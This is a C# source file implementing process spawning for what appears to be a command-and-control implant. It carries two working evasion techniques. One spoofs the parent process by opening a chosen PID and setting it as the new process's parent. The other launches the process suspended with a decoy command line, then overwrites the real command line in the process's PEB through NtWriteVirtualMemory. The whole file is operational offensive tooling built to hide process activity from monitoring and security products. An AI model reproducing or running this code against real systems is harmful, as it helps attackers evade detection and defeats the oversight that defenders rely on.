using Agent.Interfaces;
using Microsoft.Win32.SafeHandles;
using System.Collections.Concurrent;
using System.Diagnostics;
using System.Runtime.InteropServices;
using Agent.Models;

namespace Agent.Utilities
{
    public class ProcessSpawner : ISpawner
    {
        private const int PipeReadBufferSize = 4096;
        private const int ProcThreadAttributeParentProcess = 0x00020000;
        private const int Utf16CharByteSize = 2;

        private readonly IMessageManager messageManager;
        private readonly ConcurrentDictionary<string, SafeProcessHandle> processes = new();

        public ProcessSpawner(IMessageManager messageManager)
        {
            this.messageManager = messageManager;
        }

        public Task<bool> Spawn(SpawnOptions opts)
        {
            if (!TryCreateProcess(opts, out Native.PROCESS_INFORMATION pInfo, out var hStdOutRead, out var hStdOutWrite))
            {
                messageManager.AddTaskResponse(new TaskResponse()
                {
                    task_id = opts.task_id,
                    user_output = $"Failed to spawn process {Marshal.GetLastWin32Error()}",
                    completed = true,
                    status = "error"
                });
                return Task.FromResult(false);
            }

            // Close parent's write end immediately after CreateProcess succeeds so the reader observes EOF on child exit
            if (hStdOutWrite != IntPtr.Zero)
            {
                Native.CloseHandle(hStdOutWrite);
                hStdOutWrite = IntPtr.Zero;
            }

            var safeProcessHandle = new SafeProcessHandle(pInfo.hProcess, ownsHandle: true);
            this.processes.AddOrUpdate(opts.task_id, safeProcessHandle, (_, existing) =>
            {
                existing.Dispose();
                return safeProcessHandle;
            });

            if (!string.IsNullOrEmpty(opts.spoofedcommandline))
            {
                var spoofStatus = TrySpoofCommandLine(pInfo, opts);
                if (spoofStatus != Native.NTSTATUS.Success)
                {
                    messageManager.WriteLine($"[SpoofCommandLine] Failed with status 0x{(uint)spoofStatus:X8}", opts.task_id, false, "error");
                }
            }

            // Process will be stopped if we spoof command lines or if we are starting it suspended
            // If we're JUST process spoofing, we need to start the process
            if (!opts.suspended && !string.IsNullOrEmpty(opts.spoofedcommandline))
            {
                Native.ResumeThread(pInfo.hThread);
            }

            messageManager.WriteLine($"Process Started with ID: {pInfo.dwProcessId}", opts.task_id, false);
            if (!opts.output)
            {
                CleanUp(hStdOutRead, hStdOutWrite, pInfo);
                return Task.FromResult(true);
            }

            GetProcessOutput(hStdOutRead, hStdOutWrite, pInfo, opts.task_id);

            return Task.FromResult(true);
        }

        private Native.NTSTATUS TrySpoofCommandLine(Native.PROCESS_INFORMATION processInfo, SpawnOptions opts)
        {
            IntPtr processHandle = processInfo.hProcess;
            if (processHandle == IntPtr.Zero || string.IsNullOrEmpty(opts.commandline))
            {
                return Native.NTSTATUS.Error;
            }

            Native.PROCESS_BASIC_INFORMATION pbi = new Native.PROCESS_BASIC_INFORMATION();
            uint sizePtr = 0;

            uint queryResult = Native.NtQueryInformationProcess(
                processHandle,
                0,
                ref pbi,
                Marshal.SizeOf<Native.PROCESS_BASIC_INFORMATION>(),
                ref sizePtr
            );

            if (queryResult != (uint)Native.NTSTATUS.Success)
            {
                return (Native.NTSTATUS)queryResult;
            }

            if (pbi.PebBaseAddress == IntPtr.Zero)
            {
                return Native.NTSTATUS.Error;
            }

            if (!TryReadRemoteStruct<Native.PEB>(pbi.PebBaseAddress, processHandle, out var peb, out var readStatus))
            {
                return readStatus;
            }

            if (peb.ProcessParameters64 == IntPtr.Zero)
            {
                return Native.NTSTATUS.Error;
            }

            if (!TryReadRemoteStruct<Native.RTL_USER_PROCESS_PARAMETERS>(peb.ProcessParameters64, processHandle, out var procParams, out readStatus))
            {
                return readStatus;
            }

            int originalCommandLength = procParams.CommandLine.Length;
            int cmdLineLength = Utf16CharByteSize * opts.commandline.Length;

            if (originalCommandLength <= 0 || procParams.CommandLine.buffer == IntPtr.Zero || cmdLineLength > originalCommandLength)
            {
                messageManager.WriteLine(
                    $"[SpoofCommandLine] Real command line length ({cmdLineLength} bytes) exceeds spoofed command line buffer length ({originalCommandLength} bytes).",
                    opts.task_id,
                    false,
                    "error");
                return Native.NTSTATUS.Error;
            }

            IntPtr realCommandAddr = IntPtr.Zero;
            IntPtr comZeroAddr = IntPtr.Zero;

            try
            {
                realCommandAddr = Marshal.StringToHGlobalUni(opts.commandline);
                comZeroAddr = Marshal.AllocHGlobal(originalCommandLength);
                Native.RtlZeroMemory(comZeroAddr, originalCommandLength);

                // Zero out the remote command line buffer and write the real command
                Native.NTSTATUS ntstatus = Native.NtWriteVirtualMemory(
                    processHandle,
                    procParams.CommandLine.buffer,
                    comZeroAddr,
                    (uint)originalCommandLength,
                    ref sizePtr);

                if (ntstatus != Native.NTSTATUS.Success)
                {
                    return ntstatus;
                }

                ntstatus = Native.NtWriteVirtualMemory(
                    processHandle,
                    procParams.CommandLine.buffer,
                    realCommandAddr,
                    (uint)cmdLineLength,
                    ref sizePtr);

                if (ntstatus != Native.NTSTATUS.Success)
                {
                    return ntstatus;
                }

                string? unicodeString = Marshal.PtrToStringUni(realCommandAddr);
                messageManager.WriteLine($"[RealCommandLine] {unicodeString}", opts.task_id, false);
                return ntstatus;
            }
            finally
            {
                if (realCommandAddr != IntPtr.Zero)
                {
                    Marshal.FreeHGlobal(realCommandAddr);
                }

                if (comZeroAddr != IntPtr.Zero)
                {
                    Marshal.FreeHGlobal(comZeroAddr);
                }
            }
        }

        private bool TryReadRemoteStruct<T>(IntPtr baseAddress, IntPtr handle, out T result, out Native.NTSTATUS status) where T : struct
        {
            result = default;
            int structSize = Marshal.SizeOf<T>();
            IntPtr objAllocMemAddr = Marshal.AllocHGlobal(structSize);

            try
            {
                Native.RtlZeroMemory(objAllocMemAddr, structSize);

                uint getSize = 0;
                status = Native.NtReadVirtualMemory(
                    handle,
                    baseAddress,
                    objAllocMemAddr,
                    (uint)structSize,
                    ref getSize);

                if (status != Native.NTSTATUS.Success)
                {
                    return false;
                }

                result = Marshal.PtrToStructure<T>(objAllocMemAddr);
                return true;
            }
            finally
            {
                Marshal.FreeHGlobal(objAllocMemAddr);
            }
        }

        private bool TryCreateNamedPipe(string task_id, ref Native.SECURITY_ATTRIBUTES saHandles, out IntPtr shStdOutRead, out IntPtr shStdOutWrite)
        {
            if (!Native.CreatePipe(out shStdOutRead, out shStdOutWrite, ref saHandles, 0))
            {
                shStdOutRead = IntPtr.Zero;
                shStdOutWrite = IntPtr.Zero;
                messageManager.WriteLine($"[CreatePipe] {Marshal.GetLastPInvokeErrorMessage()}", task_id, true, "error");
                return false;
            }

            if (!Native.SetHandleInformation(shStdOutRead, Native.HANDLE_FLAGS.INHERIT, 0))
            {
                messageManager.WriteLine($"[SetHandleInformation] {Marshal.GetLastPInvokeErrorMessage()}", task_id, true, "error");
                Native.CloseHandle(shStdOutRead);
                Native.CloseHandle(shStdOutWrite);
                shStdOutRead = IntPtr.Zero;
                shStdOutWrite = IntPtr.Zero;
                return false;
            }

            return true;
        }

        private bool TryCreateProcess(SpawnOptions opts, out Native.PROCESS_INFORMATION pi, out IntPtr hStdOutRead, out IntPtr hStdOutWrite)
        {
            hStdOutWrite = IntPtr.Zero;
            hStdOutRead = IntPtr.Zero;
            pi = new Native.PROCESS_INFORMATION();

            var sInfoEx = new Native.STARTUPINFOEX();
            sInfoEx.StartupInfo.cb = Marshal.SizeOf(sInfoEx);
            sInfoEx.StartupInfo.dwFlags = Native.STARTF_USESHOWWINDOW;

            var saHandles = new Native.SECURITY_ATTRIBUTES()
            {
                nLength = Marshal.SizeOf<Native.SECURITY_ATTRIBUTES>(),
                bInheritHandle = true,
                lpSecurityDescriptor = IntPtr.Zero
            };

            IntPtr lpValue = IntPtr.Zero;
            IntPtr parentHandle = IntPtr.Zero;
            bool attributeListInitialized = false;
            bool result = false;

            try
            {
                if (opts.output)
                {
                    if (!TryCreateNamedPipe(opts.task_id, ref saHandles, out hStdOutRead, out hStdOutWrite))
                    {
                        this.messageManager.WriteLine($"[Named Pipe Creation] {Marshal.GetLastPInvokeErrorMessage()}", opts.task_id, true, "error");
                        return false;
                    }

                    if (hStdOutRead == IntPtr.Zero || hStdOutWrite == IntPtr.Zero)
                    {
                        return false;
                    }

                    sInfoEx.StartupInfo.hStdError = hStdOutWrite;
                    sInfoEx.StartupInfo.hStdOutput = hStdOutWrite;
                }

                if (opts.parent > 0)
                {
                    var dupStdOut = IntPtr.Zero;
                    if (!AddSpoofParent(opts, ref sInfoEx, ref lpValue, out parentHandle, ref hStdOutWrite, ref dupStdOut, out attributeListInitialized))
                    {
                        return false;
                    }
                }

                sInfoEx.StartupInfo.dwFlags = Native.STARTF_USESHOWWINDOW | Native.STARTF_USESTDHANDLES;
                var pSec = new Native.SECURITY_ATTRIBUTES();
                var tSec = new Native.SECURITY_ATTRIBUTES();
                pSec.nLength = Marshal.SizeOf(pSec);
                tSec.nLength = Marshal.SizeOf(tSec);

                string cmdLine;
                if (string.IsNullOrEmpty(opts.spoofedcommandline))
                {
                    cmdLine = opts.commandline;
                    messageManager.WriteLine($"[Real CommandLine] {cmdLine}", opts.task_id, false);
                }
                else
                {
                    cmdLine = opts.spoofedcommandline;
                    messageManager.WriteLine($"[Spoofed CommandLine] {cmdLine}", opts.task_id, false);
                }

                Native.CreateProcessFlags flags;
                if (opts.suspended || !string.IsNullOrEmpty(opts.spoofedcommandline))
                {
                    messageManager.WriteLine("Starting Process Suspended", opts.task_id, false);
                    flags = Native.CreateProcessFlags.CREATE_SUSPENDED | Native.CreateProcessFlags.EXTENDED_STARTUPINFO_PRESENT | Native.CreateProcessFlags.CREATE_NEW_CONSOLE;
                }
                else
                {
                    messageManager.WriteLine("Starting Process", opts.task_id, false);
                    flags = Native.CreateProcessFlags.EXTENDED_STARTUPINFO_PRESENT | Native.CreateProcessFlags.CREATE_NEW_CONSOLE;
                }

                result = Native.CreateProcess(null, cmdLine, pSec, tSec, true, flags, IntPtr.Zero, null, ref sInfoEx, out pi);

                if (!result)
                {
                    messageManager.WriteLine($"[Create Process] {Marshal.GetLastPInvokeErrorMessage()}", opts.task_id, true, "error");
                }
            }
            catch (Exception ex)
            {
                messageManager.WriteLine($"[Create Process] {ex.Message}", opts.task_id, true, "error");
                pi = new Native.PROCESS_INFORMATION();
                result = false;
            }
            finally
            {
                if (attributeListInitialized && sInfoEx.lpAttributeList != IntPtr.Zero)
                {
                    Native.DeleteProcThreadAttributeList(sInfoEx.lpAttributeList);
                }

                if (sInfoEx.lpAttributeList != IntPtr.Zero)
                {
                    Marshal.FreeHGlobal(sInfoEx.lpAttributeList);
                }

                if (lpValue != IntPtr.Zero)
                {
                    Marshal.FreeHGlobal(lpValue);
                }

                if (parentHandle != IntPtr.Zero)
                {
                    Native.CloseHandle(parentHandle);
                }

                if (!result)
                {
                    if (hStdOutRead != IntPtr.Zero)
                    {
                        Native.CloseHandle(hStdOutRead);
                        hStdOutRead = IntPtr.Zero;
                    }

                    if (hStdOutWrite != IntPtr.Zero)
                    {
                        Native.CloseHandle(hStdOutWrite);
                        hStdOutWrite = IntPtr.Zero;
                    }
                }
            }

            return result;
        }

        private void GetProcessOutput(IntPtr hStdOutRead, IntPtr hStdOutWrite, Native.PROCESS_INFORMATION pInfo, string task_id)
        {
            if (hStdOutWrite != IntPtr.Zero)
            {
                Native.CloseHandle(hStdOutWrite);
                hStdOutWrite = IntPtr.Zero;
            }

            _ = Task.Run(async () =>
            {
                try
                {
                    if (hStdOutRead == IntPtr.Zero)
                    {
                        messageManager.Write(string.Empty, task_id, true);
                        return;
                    }

                    using var safeHandle = new SafeFileHandle(hStdOutRead, ownsHandle: false);
                    using var stream = new FileStream(safeHandle, FileAccess.Read, PipeReadBufferSize, isAsync: false);
                    using var reader = new StreamReader(stream, detectEncodingFromByteOrderMarks: true);

                    char[] buf = new char[PipeReadBufferSize];
                    int bytesRead;
                    while ((bytesRead = await reader.ReadAsync(buf, 0, buf.Length).ConfigureAwait(false)) > 0)
                    {
                        messageManager.Write(new string(buf, 0, bytesRead), task_id, false);
                    }

                    messageManager.Write(string.Empty, task_id, true);
                }
                catch (Exception ex)
                {
                    messageManager.Write($"Error reading from process output: {ex.Message}", task_id, true, "error");
                }
                finally
                {
                    CleanUp(hStdOutRead, IntPtr.Zero, pInfo);
                }
            });
        }

        private void CleanUp(IntPtr hStdOutRead, IntPtr hStdOutWrite, Native.PROCESS_INFORMATION pInfo)
        {
            if (hStdOutRead != IntPtr.Zero)
            {
                Native.CloseHandle(hStdOutRead);
            }

            if (hStdOutWrite != IntPtr.Zero)
            {
                Native.CloseHandle(hStdOutWrite);
            }

            // pInfo.hProcess is owned solely by the SafeProcessHandle registered in this.processes
            if (pInfo.hThread != IntPtr.Zero)
            {
                Native.CloseHandle(pInfo.hThread);
            }
        }

        private bool AddSpoofParent(
            SpawnOptions opts,
            ref Native.STARTUPINFOEX siEx,
            ref IntPtr lpValueProc,
            out IntPtr parentHandle,
            ref IntPtr hStdOutWrite,
            ref IntPtr hDupStdOutWrite,
            out bool attributeListInitialized)
        {
            parentHandle = IntPtr.Zero;
            attributeListInitialized = false;
            IntPtr lpSize = IntPtr.Zero;

            var success = Native.InitializeProcThreadAttributeList(IntPtr.Zero, 1, 0, ref lpSize);
            if (success || lpSize == IntPtr.Zero)
            {
                messageManager.WriteLine($"[InitializeProcThreadAttributeList] {Marshal.GetLastPInvokeErrorMessage()}", opts.task_id, true, "error");
                return false;
            }

            siEx.lpAttributeList = Marshal.AllocHGlobal(lpSize);
            success = Native.InitializeProcThreadAttributeList(siEx.lpAttributeList, 1, 0, ref lpSize);
            if (!success)
            {
                messageManager.WriteLine($"[InitializeProcThreadAttributeList2] {Marshal.GetLastPInvokeErrorMessage()}", opts.task_id, true, "error");
                return false;
            }
            attributeListInitialized = true;

            // Get a handle to the parent process (kept open until CreateProcess completes and closed by caller's finally)
            parentHandle = Native.OpenProcess(Native.ProcessAccessFlags.CreateProcess | Native.ProcessAccessFlags.DuplicateHandle, false, opts.parent);
            if (parentHandle == IntPtr.Zero)
            {
                messageManager.WriteLine($"[OpenProcess] {Marshal.GetLastPInvokeErrorMessage()}", opts.task_id, true, "error");
                return false;
            }

            // This value must persist until the attribute list is destroyed using DeleteProcThreadAttributeList
            lpValueProc = Marshal.AllocHGlobal(IntPtr.Size);
            Marshal.WriteIntPtr(lpValueProc, parentHandle);

            success = Native.UpdateProcThreadAttribute(
                siEx.lpAttributeList,
                0,
                (IntPtr)ProcThreadAttributeParentProcess,
                lpValueProc,
                (IntPtr)IntPtr.Size,
                IntPtr.Zero,
                IntPtr.Zero);

            if (!success)
            {
                messageManager.WriteLine($"[UpdateProcThreadAttribute] {Marshal.GetLastPInvokeErrorMessage()}", opts.task_id, true, "error");
                return false;
            }

            if (opts.output)
            {
                using var currentProcess = Process.GetCurrentProcess();
                IntPtr hCurrent = currentProcess.Handle;
                IntPtr hNewParent = Native.OpenProcess(Native.ProcessAccessFlags.DuplicateHandle, true, opts.parent);
                if (hNewParent == IntPtr.Zero)
                {
                    messageManager.WriteLine($"[OpenProcess] {Marshal.GetLastPInvokeErrorMessage()}", opts.task_id, true, "error");
                    return false;
                }

                try
                {
                    success = Native.DuplicateHandle(hCurrent, hStdOutWrite, hNewParent, ref hDupStdOutWrite, 0, true, Native.DUPLICATE_CLOSE_SOURCE | Native.DUPLICATE_SAME_ACCESS);
                    // DUPLICATE_CLOSE_SOURCE closes hStdOutWrite in this process regardless of success or failure
                    hStdOutWrite = IntPtr.Zero;

                    if (!success)
                    {
                        messageManager.WriteLine($"[DuplicateHandle] {Marshal.GetLastPInvokeErrorMessage()}", opts.task_id, true, "error");
                        return false;
                    }
                }
                finally
                {
                    Native.CloseHandle(hNewParent);
                }

                // The old handle would get overwritten if we're process spoofing, so we apply our backup handle here
                siEx.StartupInfo.hStdError = hDupStdOutWrite;
                siEx.StartupInfo.hStdOutput = hDupStdOutWrite;
            }

            return true;
        }

        public bool TryGetHandle(string task_id, out SafeProcessHandle? handle)
        {
            return this.processes.TryGetValue(task_id, out handle);
        }
    }
}
